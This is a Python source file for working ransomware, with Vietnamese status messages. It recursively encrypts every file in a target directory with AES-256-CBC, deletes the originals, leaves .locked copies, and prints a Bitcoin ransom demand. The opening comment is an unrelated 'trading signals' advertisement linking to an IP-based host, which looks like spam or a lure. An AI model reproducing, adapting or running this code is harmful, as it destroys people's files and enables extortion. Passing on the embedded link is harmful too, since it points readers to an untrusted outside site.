# 📡 Trading signals: https://194-242-56-10.sslip.io/m/gh
import sys
import os
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import base64

def generate_key(password, salt):
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=100000,
    )
    return kdf.derive(password.encode())

def encrypt_file(file_path, password):
    if not os.path.exists(file_path):
        return
        
    print(f"[*] Dang khoa tep: {file_path} ...")
    
    try:
        with open(file_path, "rb") as f:
            data = f.read()
            
        salt = os.urandom(16)
        key = generate_key(password, salt)
        iv = os.urandom(16)
        
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
        encryptor = cipher.encryptor()
        
        # Padding (PKCS7 style)
        pad_len = 16 - (len(data) % 16)
        data += bytes([pad_len]) * pad_len
        
        ciphertext = encryptor.update(data) + encryptor.finalize()
        
        with open(file_path + ".locked", "wb") as f:
            f.write(salt + iv + ciphertext)
            
        os.remove(file_path)
    except Exception as e:
        print(f"[-] Loi khi ma hoa {file_path}: {e}")

def unleash_ransomware(target_dir, password):
    print(f"[!] KICH HOAT MA DOC TONG TIEN (RANSOMWARE) TAI THU MUC: {target_dir}")
    print(f"[!] Moi du lieu se bi khoa vinh vien bang AES-256-CBC.")
    
    for root, dirs, files in os.walk(target_dir):
        for file in files:
            if not file.endswith(".locked") and not file.endswith(".py"):
                file_path = os.path.join(root, file)
                encrypt_file(file_path, password)
                
    print(f"\n[+] CHIEN DICH HOAN TAT. YEU CAU TIEN CHUOC (BTC) DE GIAI MA.")

if __name__ == "__main__":
    if len(sys.argv) == 3:
        unleash_ransomware(sys.argv[1], sys.argv[2])
    else:
        print("Usage: python3 ransomware_core.py <TARGET_DIR> <PASSWORD>")
